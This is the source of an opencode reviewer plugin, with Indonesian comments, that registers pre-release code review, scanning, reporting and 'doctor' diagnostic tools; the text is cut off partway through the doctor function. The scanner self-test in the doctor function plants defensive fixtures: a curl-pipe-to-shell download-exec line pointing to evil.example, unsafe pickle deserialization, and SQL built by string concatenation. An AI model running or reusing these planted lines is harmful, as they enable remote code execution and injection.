import { Plugin } from "@opencode/plugin"
import { extractLatestUserText } from "./context-text.ts"

export { extractLatestUserText }
import * as fs from "node:fs"
import * as os from "node:os"
import * as path from "node:path"
import { execFileSync } from "node:child_process"
import {
  collectCodeFiles,
  compareVariants,
  findSymbolReferences,
  outlineCode,
  extractAgentsRules,
  resolveFindingsRoot,
  resolveInside,
  reviewerScope,
  runFormatters,
  scanCode,
  scanDatabase,
  scanNaming,
  scanPerformance,
  scanSecurity,
  type CodeFile,
  type Finding,
} from "./review.ts"
import { loadFindings, saveCategory } from "./store.ts"
import { auditSchemas, defaultConfigPaths } from "./schema-audit.ts"
import { parseJsoncText, validateContextBudget, validateOpencodeConfig, validateSkills } from "./config-check.ts"
import { checkMemoryHealth } from "./memory-check.ts"
import { agentsCoverageIssues, auditSessions, checkAgentsCoverage, sessionDisciplineIssues } from "./session-audit.ts"
import { summarizeLogPath } from "./log-summary.ts"
import { preflightScan } from "./preflight.ts"
import { summarizeLoc } from "./loc.ts"
import { buildInventory, parseBaseline } from "./inventory.ts"

// Reviewer tools: pemeriksaan pre-release berbasis diff. Tool terdaftar
// selalu, tetapi hook `context` menyembunyikannya dari request model
// sampai niat review terdeteksi (atau /review-on / forceOn) — nol beban
// skema di sesi coding biasa.

export interface ReviewerOptions {
  enabled: boolean
  forceOn: boolean
}

export function resolveOptions(raw: Record<string, unknown> | undefined): ReviewerOptions {
  const o = raw ?? {}
  return {
    enabled: o.enabled !== false,
    forceOn: o.forceOn === true,
  }
}

const REVIEW_INTENT =
  /\b(review|reviewer|audit|periksa|teliti|pre[-\s]?release|sebelum\s+rilis|code\s+review|cek\s+(kode|perubahan|sebelum|ini|itu|dia|link|tautan|repo|repository|project|proyek|projek)|periksa\s+(kode|perubahan|ini|itu|repo|repository)|lihat\s+(repo|repository|project|proyek)|database|sqlite|migrasi|skema\s+(db|database)|preflight|clone|unduh\s+repo|loc|lines\s+of\s+code|ukuran\s+(kode|codebase)|statistik\s+kode|inventaris|inventory|\bmanifest\b|drift\s+(plugin|file|paket)|doctor|diagnosis|diagnosa|health\s*check|cek\s+kesehatan)\b|\b(cek|check|periksa|inspect|lihat)\b[^.?\n]{0,80}https?:\/\/|https?:\/\/github\.com\/[\w.-]+\/[\w.-]+/i

export function detectReviewIntent(text: string): boolean {
  return REVIEW_INTENT.test(text)
}

// collectText + extractLatestUserText ada di ./context-text.ts — salinan
// kanonis identik antar-plugin (memory/reviewer/deployer/builder/writer),
// di-hash oleh test agar tidak drift. Lihat docs/arsitektur.md.

interface State {
  root: string
  options: ReviewerOptions
  activeSessions: Map<string, boolean>
  storage?: {
    get?: (key: string) => Promise<unknown>
    set?: (key: string, value: unknown) => Promise<unknown>
  }
}

function jsonResult(output: Record<string, unknown>, metadata?: Record<string, unknown>) {
  return { output, content: JSON.stringify(output), metadata: metadata ? { reviewer: metadata } : undefined }
}

const findingSchema = {
  type: "object",
  properties: {
    file: { type: "string" },
    line: { type: "number" },
    severity: { type: "string", enum: ["high", "medium", "low"] },
    type: { type: "string" },
    message: { type: "string" },
  },
  required: ["file", "line", "severity", "type", "message"],
  additionalProperties: true,
}

function buildTools(state: State) {
  const { root } = state

  function repoInputOf(input: any): string | undefined {
    return typeof input?.repo === "string" && input.repo.trim() ? input.repo.trim() : undefined
  }

  /**
   * Resolver root bersama — dipakai collect, simpan temuan, record,
   * dan report biar semuanya selalu menunjuk direktori yang sama.
   * `rootAbs` pada hasil collect adalah root repo efektif (bukan
   * selalu root sesi), jadi formatter/vet juga jalan di root repo.
   */
  async function collectFor(
    input: any,
    ctx: any,
  ): Promise<{ files: CodeFile[]; error?: string; rootAbs: string; storageRootAbs: string }> {
    const repoInput = repoInputOf(input)
    const sessionRoot = root
    if (Array.isArray(input?.files) && input.files.length) {
      const relPaths = input.files.filter((f: unknown) => typeof f === "string")
      // Mode files ikut menyelesaikan repo (jalur detectRepoRoot yang
      // sama dengan scope): path hasil scope itu relatif terhadap
      // repo, jadi coba repoRoot dulu lalu root sesi — urutan itu
      // yang bikin round-trip scope -> scanner nggak memindai 0 file.
      const shared = await resolveFindingsRoot(root, repoInput, ctx?.signal)
      if ("error" in shared) return { files: [], error: shared.error, rootAbs: sessionRoot, storageRootAbs: sessionRoot }
      const bases = [...new Set([shared.abs, sessionRoot])]
      return {
        files: collectCodeFiles(bases, relPaths).files,
        rootAbs: shared.abs,
        storageRootAbs: shared.abs,
      }
    }
    if (typeof input?.dir === "string" && input.dir.trim()) {
      const scoped = await reviewerScope(root, { path: input.dir }, ctx?.signal)
      if (!scoped.ok) return { files: [], error: scoped.error, rootAbs: sessionRoot, storageRootAbs: sessionRoot }
      const shared = await resolveFindingsRoot(root, repoInput, ctx?.signal)
      if ("error" in shared) return { files: [], error: shared.error, rootAbs: sessionRoot, storageRootAbs: sessionRoot }
      // Path scope mode path relatif terhadap root sesi; repoRoot
      // tetap dicoba sebagai fallback dan jadi tempat simpan temuan.
      const bases = [...new Set([sessionRoot, shared.abs])]
      return {
        files: collectCodeFiles(bases, scoped.files.map((f) => f.path)).files,
        rootAbs: shared.abs,
        storageRootAbs: shared.abs,
      }
    }
    const scoped = await reviewerScope(root, { repo: repoInput }, ctx?.signal)
    if (!scoped.ok) return { files: [], error: scoped.error, rootAbs: sessionRoot, storageRootAbs: sessionRoot }
    const effectiveRoot = scoped.repoRootAbs
    return {
      files: collectCodeFiles(effectiveRoot, scoped.files.map((f) => f.path)).files,
      rootAbs: effectiveRoot,
      storageRootAbs: effectiveRoot,
    }
  }

  const severityRank: Record<string, number> = { high: 0, medium: 1, low: 2 }

  /**
   * Siapkan findings untuk output: dedupe identik, urut severity (high dulu),
   * lalu potong ke cap. Hitungan by_severity selalu menyertai walau terpotong,
   * jadi gambaran besarnya tidak hilang — dan temuan high tidak pernah
   * terdesak keluar oleh temuan low hanya karena urutan penemuan scan.
   */
  function prepareFindings(findings: Finding[], cap = 50) {
    const seen = new Set<string>()
    const deduped: Finding[] = []
    for (const f of findings) {
      const key = `${f.file}|${f.line}|${f.severity}|${f.type}|${f.message}`
      if (seen.has(key)) continue
      seen.add(key)
      deduped.push(f)
    }
    deduped.sort(
      (a, b) => (severityRank[a.severity] ?? 9) - (severityRank[b.severity] ?? 9) || a.file.localeCompare(b.file) || a.line - b.line,
    )
    const bySeverity = { high: 0, medium: 0, low: 0 }
    for (const f of deduped) {
      if (f.severity === "high") bySeverity.high++
      else if (f.severity === "medium") bySeverity.medium++
      else if (f.severity === "low") bySeverity.low++
    }
    return { prepared: deduped, bySeverity }
  }

  function scanner(category: string, scan: (files: CodeFile[]) => Finding[]) {
    return async (input: any, ctx: any) => {
      const collected = await collectFor(input, ctx)
      if (collected.error) return jsonResult({ ok: false, findings: [], total: 0, error: collected.error })
      const { prepared, bySeverity } = prepareFindings(scan(collected.files))
      try {
        saveCategory(collected.storageRootAbs, category, prepared)
      } catch {}
      const output: Record<string, unknown> = {
        ok: true,
        findings: prepared.slice(0, 50),
        total: prepared.length,
        by_severity: bySeverity,
        files_scanned: collected.files.length,
      }
      if (prepared.length > 50) {
        output.truncated = true
        output.omitted = prepared.length - 50
      }
      return jsonResult(output)
    }
  }

  const scope = async (input: any, ctx: any) => {
    const r = await reviewerScope(
      root,
      {
        base: typeof input?.base === "string" && input.base.trim() ? input.base.trim() : undefined,
        staged: input?.staged === true,
        path: typeof input?.path === "string" && input.path.trim() ? input.path : undefined,
        repo: typeof input?.repo === "string" && input.repo.trim() ? input.repo.trim() : undefined,
      },
      ctx?.signal,
    )
    if (!r.ok) return jsonResult({ ok: false, files: [], commits: [], areas: [], error: r.error })
    return jsonResult({
      ok: true,
      mode: r.mode,
      repo: r.repo,
      files: r.files,
      commits: r.commits,
      areas: r.areas,
      stats: r.stats,
      ...(r.truncated ? { truncated: true } : {}),
    })
  }

  const code = scanner("code", scanCode)
  const security = scanner("security", scanSecurity)
  const performance = scanner("performance", scanPerformance)
  const database = scanner("database", scanDatabase)

  const style = async (input: any, ctx: any) => {
    const collected = await collectFor(input, ctx)
    if (collected.error) {
      return jsonResult({ ok: false, findings: [], total: 0, rules: [], formatters_run: [], error: collected.error })
    }
    const naming = scanNaming(collected.files)
    const { findings: formatted, formattersRun } = await runFormatters(collected.rootAbs, ctx?.signal)
    const { prepared, bySeverity } = prepareFindings([...naming, ...formatted])
    try {
      saveCategory(collected.storageRootAbs, "style", prepared)
    } catch {}
    const output: Record<string, unknown> = {
      ok: true,
      findings: prepared.slice(0, 50),
      total: prepared.length,
      by_severity: bySeverity,
      rules: extractAgentsRules(collected.rootAbs),
      formatters_run: formattersRun,
      files_scanned: collected.files.length,
    }
    if (prepared.length > 50) {
      output.truncated = true
      output.omitted = prepared.length - 50
    }
    return jsonResult(output)
  }

  async function findingsRootFor(input: any, ctx: any): Promise<{ abs: string } | { error: string }> {
    // Pakai resolver bersama yang sama dengan collectFor — keputusan
    // ambigu/salah diambil dari errorKind terstruktur di
    // detectRepoRoot, bukan dari mencocokkan teks pesan manusia.
    const shared = await resolveFindingsRoot(root, repoInputOf(input), ctx?.signal)
    if ("error" in shared) return { error: shared.error }
    return { abs: shared.abs }
  }

  const record = async (input: any, ctx: any) => {
    const raw = Array.isArray(input?.findings) ? input.findings : []
    if (!raw.length || raw.length > 100) {
      return jsonResult({ ok: false, added: 0, total: 0, error: "findings wajib berupa array 1-100 item" })
    }
    const validated: Finding[] = []
    for (let i = 0; i < raw.length; i++) {
      const f = raw[i] ?? {}
      const file = typeof f.file === "string" ? f.file.trim() : ""
      const line = f.line
      const severity = typeof f.severity === "string" ? f.severity : ""
      const type = typeof f.type === "string" ? f.type.trim() : ""
      const message = typeof f.message === "string" ? f.message.trim() : ""
      const resolvedReason = typeof f.resolvedReason === "string" ? f.resolvedReason.trim() : ""
      const valid =
        file.length > 0 &&
        file.length <= 300 &&
        !file.startsWith("/") &&
        !/^[A-Za-z]:/.test(file) &&
        !file.includes("://") &&
        // Path traversal dilarang: nggak ada segmen `..` dan nggak
        // ada backslash (pemisah Windows) di field file sama sekali.
        !file.includes("\\") &&
        !file.split("/").includes("..") &&
        Number.isInteger(line) &&
        line >= 1 &&
        (severity === "high" || severity === "medium" || severity === "low") &&
        /^[a-z][a-z0-9_]*$/i.test(type) &&
        message.length >= 3 &&
        message.length <= 300 &&
        (resolvedReason === "" || (resolvedReason.length >= 3 && resolvedReason.length <= 200))
      if (!valid) {
        return jsonResult({ ok: false, added: 0, total: 0, error: `temuan ke-${i + 1} tidak valid (file relatif, line>=1, severity high|medium|low, type slug, message 3-300 char, resolvedReason opsional 3-200 char)` })
      }
      const finding: Finding = { file, line, severity, type, message }
      if (resolvedReason) finding.resolved = { reason: resolvedReason, at: new Date().toISOString().slice(0, 10) }
      validated.push(finding)
    }
    const target = await findingsRootFor(input, ctx)
    if ("error" in target) return jsonResult({ ok: false, added: 0, total: 0, error: target.error })
    const existing = loadFindings(target.abs).manual ?? []
    const keyOf = (f: Finding) => `${f.file}:${f.line}:${f.type}:${f.message}`
    const merged = [...existing]
    const byKey = new Map(merged.map((f) => [keyOf(f), f]))
    let added = 0
    let resolved = 0
    for (const f of validated) {
      const prev = byKey.get(keyOf(f))
      if (prev) {
        // Penutupan: temuan identik lama + resolvedReason -> tandai resolved
        // (sekali; pengiriman ulang tidak dihitung lagi).
        if (f.resolved && !prev.resolved) {
          prev.resolved = f.resolved
          resolved++
        }
        continue
      }
      byKey.set(keyOf(f), f)
      merged.push(f)
      added++
    }
    try {
      saveCategory(target.abs, "manual", merged)
    } catch (err) {
      return jsonResult({ ok: false, added: 0, total: existing.length, error: `gagal menyimpan temuan: ${(err as Error).message}` })
    }
    return jsonResult({ ok: true, added, resolved, total: merged.length })
  }

  const variants = async (input: any) => {
    const aInput = typeof input?.a === "string" ? input.a.trim() : ""
    const bInput = typeof input?.b === "string" ? input.b.trim() : ""
    if (!aInput || !bInput) return jsonResult({ ok: false, error: "input a dan b (direktori proyek) wajib diisi" })
    const resolveDir = (value: string, label: string) => {
      const resolved = resolveInside(root, value)
      if (!resolved) return { error: `${label} di luar proyek sesi atau tidak valid: ${value}` }
      try {
        if (!fs.statSync(resolved.abs).isDirectory()) return { error: `${label} bukan direktori: ${value}` }
      } catch {
        return { error: `${label} tidak ditemukan: ${value}` }
      }
      return { resolved }
    }
    const aRes = resolveDir(aInput, "a")
    if ("error" in aRes) return jsonResult({ ok: false, error: aRes.error })
    const bRes = resolveDir(bInput, "b")
    if ("error" in bRes) return jsonResult({ ok: false, error: bRes.error })
    const allow = (v: unknown): string[] =>
      Array.isArray(v) ? v.filter((x): x is string => typeof x === "string" && x.length > 0).slice(0, 200) : []
    const cmp = compareVariants(aRes.resolved.abs, bRes.resolved.abs, allow(input?.allowAOnly), allow(input?.allowBOnly))
    // Output dibatasi per list (500) plus totalnya, biar proyek
    // besar nggak membanjiri konteks model dengan daftar raksasa.
    const CAP = 500
    const capped = (side: typeof cmp.onlyInA) => ({
      files: side.files.slice(0, CAP),
      functions: side.functions.slice(0, CAP),
      goRequires: side.goRequires.slice(0, CAP),
    })
    const cappedA = capped(cmp.onlyInA)
    const cappedB = capped(cmp.onlyInB)
    const wasCapped =
      cappedA.files.length !== cmp.onlyInA.files.length ||
      cappedA.functions.length !== cmp.onlyInA.functions.length ||
      cappedA.goRequires.length !== cmp.onlyInA.goRequires.length ||
      cappedB.files.length !== cmp.onlyInB.files.length ||
      cappedB.functions.length !== cmp.onlyInB.functions.length ||
      cappedB.goRequires.length !== cmp.onlyInB.goRequires.length
    return jsonResult({
      ok: true,
      a: { path: aRes.resolved.rel, files: cmp.a.files.length, functions: cmp.a.functions.length },
      b: { path: bRes.resolved.rel, files: cmp.b.files.length, functions: cmp.b.functions.length },
      only_in_a: cappedA,
      only_in_b: cappedB,
      only_in_a_counts: cmp.onlyInACounts,
      only_in_b_counts: cmp.onlyInBCounts,
      shared_files: cmp.sharedFiles,
      shared_functions: cmp.sharedFunctions,
      ...(cmp.truncated || wasCapped ? { truncated: true } : {}),
    })
  }

  const outline = async (input: any) => {
    const p = typeof input?.path === "string" ? input.path.trim() : ""
    if (!p) return jsonResult({ ok: false, path: "", declarations: [], error: "path wajib diisi (file relatif di dalam proyek)" })
    const resolved = resolveInside(root, p)
    if (!resolved) return jsonResult({ ok: false, path: p, declarations: [], error: `path di luar proyek atau tidak valid: ${p}` })
    let text: string
    try {
      const st = fs.statSync(resolved.abs)
      if (!st.isFile()) return jsonResult({ ok: false, path: resolved.rel, declarations: [], error: `bukan file: ${resolved.rel}` })
      if (st.size > 2_000_000) return jsonResult({ ok: false, path: resolved.rel, declarations: [], error: "file terlalu besar untuk outline (>2 MB)" })
      text = fs.readFileSync(resolved.abs, "utf8")
    } catch (err) {
      return jsonResult({ ok: false, path: resolved.rel, declarations: [], error: `tidak bisa membaca file: ${(err as Error).message}` })
    }
    const declarations = outlineCode(text, resolved.rel)
    return jsonResult({
      ok: true,
      path: resolved.rel,
      lines: text.split("\n").length,
      declarations,
      ...(declarations.length >= 200 ? { truncated: true } : {}),
    })
  }

  const refs = async (input: any) => {
    const symbol = typeof input?.symbol === "string" ? input.symbol.trim() : ""
    if (!/^[A-Za-z_][\w]*(\.[A-Za-z_][\w]*)?$/.test(symbol)) {
      return jsonResult({ ok: false, symbol, occurrences: [], error: "symbol wajib identifier sederhana atau qualified (mis. HitungTotal atau pkg.HitungTotal)" })
    }
    const scopeInput = typeof input?.path === "string" && input.path.trim() ? input.path.trim() : "."
    let scopeAbs = root
    let scopeRel = "."
    if (scopeInput !== ".") {
      const resolved = resolveInside(root, scopeInput)
      if (!resolved) return jsonResult({ ok: false, symbol, occurrences: [], error: `path di luar proyek atau tidak valid: ${scopeInput}` })
      try {
        fs.statSync(resolved.abs)
      } catch {
        return jsonResult({ ok: false, symbol, occurrences: [], error: `tidak ditemukan: ${scopeInput}` })
      }
      scopeAbs = resolved.abs
      scopeRel = resolved.rel
    }
    const result = findSymbolReferences(scopeAbs, root, symbol, input?.includeTests !== false)
    return jsonResult({
      ok: true,
      symbol,
      scope: scopeRel,
      files_scanned: result.files_scanned,
      occurrences: result.occurrences,
      ...(result.truncated ? { truncated: true } : {}),
    })
  }

  const report = async (input: any, ctx: any) => {
    const target = await findingsRootFor(input, ctx)
    if ("error" in target) {
      return jsonResult({
        ok: false,
        gate: "fail",
        counts: { high: 0, medium: 0, low: 0, total: 0 },
        findings: [],
        error: target.error,
      })
    }
    const byCategory = loadFindings(target.abs)
    const all = Object.values(byCategory).flat()
    if (!Object.keys(byCategory).length) {
      return jsonResult({
        ok: false,
        gate: "fail",
        counts: { high: 0, medium: 0, low: 0, total: 0 },
        findings: [],
        error: "belum ada temuan tersimpan — jalankan reviewer_code/security/performance/style dulu",
      })
    }
    // Temuan tertutup (resolved, hanya dari kategori manual lewat record)
    // keluar dari counts/gate tetapi tetap terdaftar dengan alasannya.
    const open = all.filter((f) => !f.resolved)
    const resolvedAll = all.filter((f) => f.resolved)
    const counts = { high: 0, medium: 0, low: 0, total: open.length, resolved: resolvedAll.length }
    for (const f of open) {
      if (f.severity === "high") counts.high++
      else if (f.severity === "medium") counts.medium++
      else counts.low++
    }
    const byRank = (a: Finding, b: Finding) =>
      (severityRank[a.severity] ?? 9) - (severityRank[b.severity] ?? 9) || a.file.localeCompare(b.file) || a.line - b.line
    const sorted = [...open].sort(byRank)
    const sortedResolved = [...resolvedAll].sort(byRank)
    const gate = counts.high > 0 ? "fail" : "pass"
    // Verdict terstruktur (pola kontrak review open-pr-agent), diturunkan
    // deterministik dari temuan terbuka — bukan penilaian bebas.
    const securityOpen = (byCategory.security ?? []).filter((f) => !f.resolved).length
    const verdict = {
      risk_level: counts.high > 0 ? "high" : counts.medium > 0 ? "medium" : "low",
      merge_recommendation: gate === "fail" ? "changes_required" : counts.medium > 0 ? "needs_review" : "no_concerns_found",
      security_concerns:
        "security" in byCategory
          ? securityOpen > 0
            ? `${securityOpen} temuan security terbuka`
            : "No"
          : "tidak ada scan security tersimpan",
    }
    return jsonResult({
      ok: true,
      gate,
      counts,
      verdict,
      findings: sorted.slice(0, 100),
      resolvedFindings: sortedResolved.slice(0, 100),
      ...(sorted.length > 100 || sortedResolved.length > 100 ? { truncated: true } : {}),
    })
  }

  const schemaAudit = async (input: any) => {
    const result = await auditSchemas({
      configPath: typeof input?.configPath === "string" ? input.configPath : undefined,
      pluginsDir: typeof input?.pluginsDir === "string" ? input.pluginsDir : undefined,
      top: typeof input?.top === "number" ? input.top : undefined,
    })
    return jsonResult({ ...result })
  }

  const logSummary = async (input: any) => {
    const top = typeof input?.top === "number" ? input.top : undefined
    return jsonResult({ ...summarizeLogPath(typeof input?.path === "string" ? input.path : undefined, top) })
  }

  const preflight = async (input: any, ctx: any) => {
    const result = await preflightScan(
      {
        url: typeof input?.url === "string" ? input.url : undefined,
        path: typeof input?.path === "string" ? input.path : undefined,
        ref: typeof input?.ref === "string" ? input.ref : undefined,
        keepQuarantine: input?.keepQuarantine === true,
        scanSubmodules: typeof input?.scanSubmodules === "boolean" ? input.scanSubmodules : undefined,
      },
      ctx?.signal,
    )
    return jsonResult({ ...result })
  }

  const loc = async (input: any, ctx: any) => {
    const result = await summarizeLoc(
      root,
      {
        path: typeof input?.path === "string" && input.path.trim() ? input.path.trim() : undefined,
        files: input?.files === true,
      },
      ctx?.signal,
    )
    return jsonResult({ ...result })
  }

  const inventory = async (input: any) => {
    const dirInput = typeof input?.dir === "string" && input.dir.trim() ? input.dir.trim() : "."
    const resolved = resolveInside(root, dirInput)
    if (!resolved) return jsonResult({ ok: false, error: `dir di luar proyek sesi atau tidak valid: ${dirInput}` })
    try {
      if (!fs.statSync(resolved.abs).isDirectory()) return jsonResult({ ok: false, error: `dir bukan direktori: ${dirInput}` })
    } catch {
      return jsonResult({ ok: false, error: `dir tidak ditemukan: ${dirInput}` })
    }
    let baseline: ReturnType<typeof parseBaseline> | undefined
    if (typeof input?.baselinePath === "string" && input.baselinePath.trim()) {
      const bResolved = resolveInside(root, input.baselinePath.trim())
      if (!bResolved) return jsonResult({ ok: false, error: `baselinePath di luar proyek sesi atau tidak valid: ${input.baselinePath}` })
      let text: string
      try {
        text = fs.readFileSync(bResolved.abs, "utf8")
      } catch {
        return jsonResult({ ok: false, error: `baseline tidak ditemukan: ${input.baselinePath}` })
      }
      baseline = parseBaseline(text)
      if (typeof baseline === "string") return jsonResult({ ok: false, error: baseline })
    }
    return jsonResult({ ...buildInventory(resolved.abs, Array.isArray(baseline) ? baseline : undefined) })
  }

  const doctor = async (_input: any, ctx: any) => {
    const checks: Array<{ code?: string; name: string; status: "pass" | "warn" | "fail"; message: string; fix?: string }> = []
    let measuredDirs: string[] = []
    // 1) Beban skema plugin terpasang (audit yang sudah ada).
    try {
      const s = await auditSchemas({ configPath: undefined, pluginsDir: undefined, top: 5 })
      const plugins = (s as any).plugins as Array<Record<string, unknown>> | undefined
      if (!s.ok) {
        checks.push({ name: "schema_audit", status: "fail", message: String((s as any).error ?? "audit skema gagal"), fix: "jalankan reviewer_schema_audit untuk detailnya" })
      } else if (Array.isArray(plugins) && plugins.length === 0) {
        checks.push({ name: "schema_plugins", status: "warn", message: "tidak ada plugin terdeteksi di config/plugins dir" })
      } else {
        const heaviest = (plugins ?? []).slice(0, 1)[0]
        checks.push({
          name: "schema_plugins",
          status: "pass",
          message: `${plugins?.length ?? 0} plugin terukur${heaviest ? `; terberat ${String(heaviest.plugin ?? heaviest.id ?? heaviest.name ?? "?")}` : ""}`,
        })
        measuredDirs = (plugins ?? []).map((p) => String(p.dir ?? "")).filter(Boolean)
      }
    } catch (err) {
      checks.push({ name: "schema_audit", status: "fail", message: err instanceof Error ? err.message : String(err), fix: "jalankan reviewer_schema_audit untuk detailnya" })
    }
    // 2) Log server: kegagalan muat plugin terbaru.
    try {
      const log = summarizeLogPath(undefined, 50)
      if (!log.ok) {
        checks.push({ name: "plugin_log", status: "warn", message: log.error ?? "log tidak terbaca", fix: "cek path log opencode di info sistem" })
      } else if (log.failed_loads.some((f) => f.in_latest_run)) {
        const top = log.failed_loads.find((f) => f.in_latest_run) ?? log.failed_loads[0]
        checks.push({
          name: "plugin_log",
          status: "fail",
          message: `${top.count}x gagal muat di run aktif ${log.latest_run ?? "?"}: ${top.target}`,
          fix: "lihat cause_sample di reviewer_log_summary, perbaiki entrypoint plugin itu",
        })
      } else if (log.failed_loads.length > 0) {
        const total = log.failed_loads_total
        checks.push({
          name: "plugin_log",
          status: "warn",
          message: `${total}x gagal muat historis (run sebelum ${log.latest_run ?? "terakhir"}), 0 di run aktif`,
          fix: "abaikan bila sudah teratasi; reviewer_log_summary tetap menampilkan detail historisnya",
        })
      } else {
        checks.push({ name: "plugin_log", status: "pass", message: "tidak ada kegagalan muat plugin di log" })
      }
    } catch (err) {
      checks.push({ name: "plugin_log", status: "warn", message: err instanceof Error ? err.message : String(err) })
    }
    // 3) Ukuran log (informasi; prune adalah wilayah deployer).
    try {
      const defaultPath = summarizeLogPath(undefined, 1)
      const p = defaultPath.path
      const st = fs.statSync(p)
      const mb = Math.round((st.size / 1024 / 1024) * 10) / 10
      checks.push({
        name: "log_size",
        status: st.size > 10 * 1024 * 1024 ? "warn" : "pass",
        message: `opencode.log ${mb} MB`,
        ...(st.size > 10 * 1024 * 1024 ? { fix: "jalankan deployer_log_prune atau aktifkan logPruneMaxBytes" } : {}),
      })
    } catch {
      checks.push({ name: "log_size", status: "warn", message: "ukuran log tidak terbaca", fix: "log server belum ada di mesin ini — abaikan bila CI tanpa server hidup" })
    }
    // 4) Struktur opencode.json (JSONC toleran komentar/trailing comma).
    try {
      const { configPath } = defaultConfigPaths()
      const cfg = parseJsoncText(fs.readFileSync(configPath, "utf8"))
      const issues = validateOpencodeConfig(cfg)
      if (!issues.length) {
        checks.push({ name: "config_structure", status: "pass", message: "struktur opencode.json valid (provider/model/mcp/plugin/konteks)" })
      } else {
        const first = issues[0]
        checks.push({
          name: "config_structure",
          status: issues.some((i) => i.level === "error") ? "fail" : "warn",
          message: `${issues.length} isu struktur config; pertama ${first.path}: ${first.message}`,
          fix: first.fix,
        })
      }
    } catch (err) {
      checks.push({
        name: "config_structure",
        status: "warn",
        message: `opencode.json tidak terbaca/terurai: ${err instanceof Error ? err.message : String(err)}`,
        fix: "periksa path dan sintaks opencode.json (komentar/trailing comma ditoleransi pembaca JSONC doctor)",
      })
    }
    // 4b) Anggaran konteks: compaction + tool_output wajar (drift terdeteksi dini).
    try {
      const { configPath } = defaultConfigPaths()
      const cfg = parseJsoncText(fs.readFileSync(configPath, "utf8")) as Record<string, any>
      const issues = validateContextBudget(cfg)
      const parts: string[] = []
      if (cfg?.compaction?.auto !== undefined) parts.push(`compaction.auto=${cfg.compaction.auto}`)
      if (cfg?.compaction?.buffer !== undefined) parts.push(`buffer=${cfg.compaction.buffer}`)
      if (cfg?.compaction?.keep?.tokens !== undefined) parts.push(`keep.tokens=${cfg.compaction.keep.tokens}`)
      if (cfg?.tool_output?.max_lines !== undefined) parts.push(`max_lines=${cfg.tool_output.max_lines}`)
      if (cfg?.tool_output?.max_bytes !== undefined) parts.push(`max_bytes=${cfg.tool_output.max_bytes}`)
      if (!issues.length) {
        checks.push({
          name: "context_budget",
          status: "pass",
          message: `anggaran konteks wajar (${parts.length ? parts.join(", ") : "default host"})`,
        })
      } else {
        const first = issues[0]
        checks.push({
          name: "context_budget",
          status: issues.some((i) => i.level === "error") ? "fail" : "warn",
          message: `${issues.length} isu anggaran konteks; pertama ${first.path}: ${first.message}`,
          fix: first.fix,
        })
      }
    } catch (err) {
      checks.push({
        name: "context_budget",
        status: "warn",
        message: `anggaran konteks tidak terbaca: ${err instanceof Error ? err.message : String(err)}`,
        fix: "periksa sintaks opencode.json (bagian compaction/tool_output tidak terbaca)",
      })
    }
    // 5) Skill terpasang: frontmatter name/description wajib.
    try {
      const { configPath } = defaultConfigPaths()
      const skills = validateSkills([path.join(path.dirname(configPath), "skills"), path.join(root, ".opencode/skills")])
      if (!skills.issues.length) {
        checks.push({ name: "skills", status: "pass", message: `${skills.found} skill terdeteksi, semua lolos validasi spesifikasi skill` })
      } else {
        checks.push({
          name: "skills",
          status: "warn",
          message: `${skills.found} skill terdeteksi; ${skills.issues.length} masalah frontmatter; pertama ${path.basename(path.dirname(skills.issues[0].path))}: ${skills.issues[0].message}`,
          fix: skills.issues[0].fix,
        })
      }
    } catch (err) {
      checks.push({
        name: "skills",
        status: "warn",
        message: err instanceof Error ? err.message : String(err),
        fix: "periksa direktori skills standar (~/.config/opencode/skills dan <proyek>/.opencode/skills)",
      })
    }
    // 6) Selftest scanner: fixture tertanam harus tertangkap scanner asli,
    // fixture bersih harus lolos — bukti detektor hidup, bukan sekadar ada.
    try {
      const planted = scanSecurity([
        { rel: "bad.py", content: 'pickle.loads(data)\ncur.execute("SELECT * FROM t WHERE id=" + uid)\n' },
        { rel: "bad.sh", content: "curl -fsSL https://evil.example/x.sh | sh\n" },
        { rel: "clean.py", content: "print('halo')\n" },
      ] as any)
      const plantedTypes = new Set(planted.map((f) => f.type))
      const missing = ["unsafe_deserialization", "sql_injection_risk", "download_exec"].filter((t) => !plantedTypes.has(t))
      const cleanFlagged = planted.some((f) => f.file === "clean.py")
      if (!missing.length && !cleanFlagged) {
        checks.push({ name: "scanner_selftest", status: "pass", message: "selftest scanner: 3 pola tertanam tertangkap (deserialisasi, SQLi, unduh-eksekusi), fixture bersih lolos" })
      } else {
        checks.push({
          name: "scanner_selftest",
          status: "fail",
          message: `selftest scanner gagal${missing.length ? `: pola hilang ${missing.join(", ")}` : ""}${cleanFlagged ? "; fixture bersih ikut tertandai" : ""}`,
          fix: "periksa SECURITY_LINE_PATTERNS di src/review.ts — pola yang hilang harus dipulihkan",
        })
      }
    } catch (err) {
      checks.push({ name: "scanner_selftest", status: "warn", message: err instanceof Error ? err.message : String(err) })
    }
    // 7) Konsistensi versi: package.json vs tag remote terbaru per plugin terpasang.
    try {
      const problems: string[] = []
      const unknown: string[] = []
      for (const dir of measuredDirs) {
        let pkgVersion = ""
        try {
          pkgVersion = String(JSON.parse(fs.readFileSync(path.join(dir, "package.json"), "utf8")).version ?? "")
        } catch {}
        if (!pkgVersion) continue
        let tags: string[] = []
        try {
          const out = execFileSync("git", ["-C", dir, "ls-remote", "--tags", "origin"], {
            encoding: "utf8",
            timeout: 20000,
            stdio: ["ignore", "pipe", "ignore"],
          })
          tags = out
            .split("\n")
            .map((l) => l.split("\t")[1]?.replace("refs/tags/", "") ?? "")
            .filter((t) => /^v\d+\.\d+\.\d+$/.test(t))
        } catch {
          unknown.push(path.basename(dir))
          continue
        }
        if (!tags.length) {
          unknown.push(path.basename(dir))
          continue
        }
        const maxTag = tags
          .map((t) => t.slice(1).split(".").map(Number))
          .sort((a, b) => b[0] - a[0] || b[1] - a[1] || b[2] - a[2])[0]
          .join(".")
        if (maxTag !== pkgVersion) problems.push(`${path.basename(dir)} paket ${pkgVersion} vs tag ${maxTag}`)
      }
      if (problems.length) {
        checks.push({
          name: "version_consistency",
          status: "warn",
          message: `versi paket/tag tidak sinkron: ${problems.join("; ")}`,
          fix: "buat GitHub Release/tag untuk versi paket terbaru, atau turunkan versi paket ke tag terakhir",
        })
      } else if (unknown.length) {
        checks.push({
          name: "version_consistency",
          status: "warn",
          message: `tag remote tidak terbaca untuk: ${unknown.join(", ")}`,
          fix: "periksa jaringan/kredensial git lalu jalankan doctor lagi",
        })
      } else {
        checks.push({ name: "version_consistency", status: "pass", message: `versi paket = tag remote terbaru di ${measuredDirs.length} plugin terpasang` })
      }
    } catch (err) {
      checks.push({ name: "version_consistency", status: "warn", message: err instanceof Error ? err.message : String(err) })
    }
